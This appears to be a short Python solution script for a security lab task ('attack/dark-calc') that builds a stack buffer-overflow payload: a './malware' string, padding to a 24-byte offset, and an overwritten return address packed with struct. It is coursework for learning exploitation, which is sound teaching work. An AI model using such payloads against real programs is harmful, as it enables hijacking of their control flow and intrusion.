#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

TODO: replace the empty payload with the bytes required by the lab.
"""
import sys
import struct
import os

TARGET = 0x401a6b
OFFSET = 24

payload  = b"./malware\x00"
payload += b"A" * (OFFSET - len(payload))
payload += struct.pack("<Q", TARGET)

sys.stdout.buffer.write(payload)
